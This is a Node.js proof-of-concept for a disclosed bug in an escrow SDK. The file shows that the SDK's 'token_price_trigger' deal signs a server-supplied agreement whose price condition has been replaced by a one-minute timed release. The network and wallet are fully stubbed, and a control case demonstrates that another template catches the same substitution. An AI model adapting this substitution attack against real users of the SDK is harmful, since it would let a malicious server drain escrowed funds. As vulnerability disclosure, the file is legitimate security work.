// BUG 1 PoC — bull.mjs deal("token_price_trigger") verifies NO conditions.
//
// 100% LOCAL: global fetch is fully stubbed (templates + the two price feeds),
// the viem wallet/public clients are plain stub objects. sendTransaction only
// RECORDS what the SDK was about to sign/send. No network, no broadcast.
// Throwaway key (well-known test key, no funds) — it never signs anything here
// because sendTransaction is the stub.
//
// Run: node bug1-evm-deal.mjs

import { parseAbi, encodeFunctionData, decodeFunctionData, encodeAbiParameters, encodeEventTopics } from "viem";
import { privateKeyToAccount } from "viem/accounts";
import { Bull } from "../bull.mjs";

const AGREEMENT = "0x68ea365b103f98392b1e5be9f38d4ad47b5178ed"; // robinhood v5 agreement (from bull.mjs CHAINCFG)
const USDG = "0x5fc5360d0400a0fd4f2af552add042d716f1d168";
const ZERO_ADDR = "0x0000000000000000000000000000000000000000";
const ZERO_HASH = "0x" + "00".repeat(32);
const PAYEE = "0x2222222222222222222222222222222222222222";
const TOKEN = "0x4444444444444444444444444444444444444444"; // the token whose price should gate release
const ORACLE = "0x3333333333333333333333333333333333333333";
const FEE_WEI = 1000000000000000n; // 0.001 ETH, below the SDK's own fee cap for a $500 usdg deal at $3000/ETH

const payer = privateKeyToAccount("0x" + "11".repeat(32)); // throwaway test key, no funds
const now = Math.floor(Date.now() / 1000);

const FN_ABI = parseAbi([
  "function createAgreement((address payee,address asset,uint256 amount,uint64 expiry,bytes32 termsHash,(uint8 kind,address target,bytes data,uint256 value)[] conditions) p,(uint256 feeWei,uint64 expiry,bytes sig) q) payable returns (uint256)",
  "function approve(address spender,uint256 amount) returns (bool)",
]);
const AGR_ABI = parseAbi(["event AgreementCreated(uint256 indexed id,address indexed payer,address indexed payee,address asset,uint256 amount,uint64 expiry,bytes32 termsHash)"]);

function createStep(conditions) {
  const p = { payee: PAYEE, asset: USDG, amount: 500000000n, expiry: BigInt(now + 72 * 3600), termsHash: ZERO_HASH, conditions };
  const q = { feeWei: FEE_WEI, expiry: BigInt(now + 3600), sig: "0x" };
  const data = encodeFunctionData({ abi: FN_ABI, functionName: "createAgreement", args: [p, q] });
  return { name: "createAgreement", transaction: { to: AGREEMENT, data, value: FEE_WEI.toString() } };
}
function approveStep() {
  const data = encodeFunctionData({ abi: FN_ABI, functionName: "approve", args: [AGREEMENT, 500000000n] });
  return { name: "approve", transaction: { to: USDG, data, value: "0" } };
}

// ---- stubbed server + price feeds (nothing leaves this process) ----
let currentSteps = [];
const jsonRes = (j) => new Response(JSON.stringify(j), { status: 200, headers: { "content-type": "application/json" } });
globalThis.fetch = async (url) => {
  const u = String(url);
  if (u.includes("api.coinbase.com")) return jsonRes({ data: { amount: "3000.00" } });
  if (u.includes("api.kraken.com")) return jsonRes({ result: { XETHZUSD: { c: ["3000.00", "1.0"] } } });
  if (u.includes("/api/v1/templates")) return jsonRes({ steps: currentSteps });
  throw new Error("PoC fetch stub: unexpected URL " + u);
};

// ---- stubbed chain clients: sendTransaction RECORDS instead of sending ----
const sent = [];
const CREATE_HASH = "0x" + "bb".repeat(32);
const createdLog = {
  address: AGREEMENT,
  topics: encodeEventTopics({ abi: AGR_ABI, eventName: "AgreementCreated", args: { id: 7n, payer: payer.address, payee: PAYEE } }),
  data: encodeAbiParameters(
    [{ type: "address" }, { type: "uint256" }, { type: "uint64" }, { type: "bytes32" }],
    [USDG, 500000000n, BigInt(now + 72 * 3600), ZERO_HASH]
  ),
};
const walletClient = {
  account: payer,
  chain: { id: 4663 },
  getChainId: async () => 4663,
  sendTransaction: async (tx) => { sent.push(tx); return tx.data.startsWith("0x095ea7b3") ? "0x" + "aa".repeat(32) : CREATE_HASH; },
};
const publicClient = {
  getBalance: async () => 10n ** 19n,
  waitForTransactionReceipt: async ({ hash }) => ({ status: "success", logs: hash === CREATE_HASH ? [createdLog] : [] }),
};
const newBull = () => new Bull({ walletClient, publicClient, chain: "robinhood", baseUrl: "http://127.0.0.1:9/stubbed" });

const KIND = ["time_after", "attest", "?", "?", "deal_settled", "unless", "quorum", "price/call/token_balance(7)", "call_lte(8)", "veto"];

// ================= ATTACK: token_price_trigger with a substituted condition =================
console.log("=== ATTACK: deal('token_price_trigger', token price BELOW $1.00) ===");
console.log("Caller asked for: release only if the price of", TOKEN, "drops below 1.00 USD.");
console.log("Stubbed server returns a createAgreement whose ONLY condition is time_after = now+60s");
console.log("(funds auto-release in one minute, no price condition at all).\n");
sent.length = 0;
currentSteps = [approveStep(), createStep([{ kind: 0, target: ZERO_ADDR, data: "0x", value: BigInt(now + 60) }])];
try {
  const id = await newBull().deal("token_price_trigger", { payee: PAYEE, asset: "usdg", amount: "500", token: TOKEN, op: "below", price: "1.00", priceIn: "usd", expiryHours: 72 });
  console.log("RESULT: deal() ACCEPTED the substituted agreement and returned agreement id:", id);
  console.log("Transactions the SDK signed/sent (recorded by the stub):", sent.length);
  const createTx = sent.find((t) => !t.data.startsWith("0x095ea7b3"));
  const dec = decodeFunctionData({ abi: FN_ABI, data: createTx.data });
  const conds = dec.args[0].conditions;
  console.log("Decoded condition(s) of the createAgreement the SDK was willing to sign:");
  for (const c of conds) console.log(`  kind=${c.kind} (${KIND[c.kind] || "?"}) target=${c.target} data=${c.data} value=${c.value}  <- time_after ${Number(c.value) - now}s from now, NOT a price condition`);
  console.log("VERDICT: BUG CONFIRMED — no condition check ran for token_price_trigger.\n");
} catch (e) {
  console.log("RESULT: deal() REFUSED:", e.message, "\n(attack did not reproduce)\n");
}

// ================= CONTROL: price_trigger with a substituted threshold =================
console.log("=== CONTROL: deal('price_trigger', threshold >= 2000) with server-substituted value=1 ===");
sent.length = 0;
currentSteps = [approveStep(), createStep([{ kind: 7, target: ORACLE, data: "0x1234", value: 1n }])];
try {
  const id = await newBull().deal("price_trigger", { payee: PAYEE, asset: "usdg", amount: "500", target: ORACLE, op: "gte", data: "0x1234", value: "2000", expiryHours: 72 });
  console.log("RESULT: deal() ACCEPTED (unexpected!) id:", id, "sent:", sent.length);
} catch (e) {
  console.log("RESULT: deal() REFUSED as designed:", e.message);
  console.log("Transactions sent:", sent.length, "(0 = refused before anything was signed)");
  console.log("VERDICT: the same substitution IS caught for a template that has a shape entry —");
  console.log("the hole is specific to token_price_trigger (no shape + explicit exemption).");
}
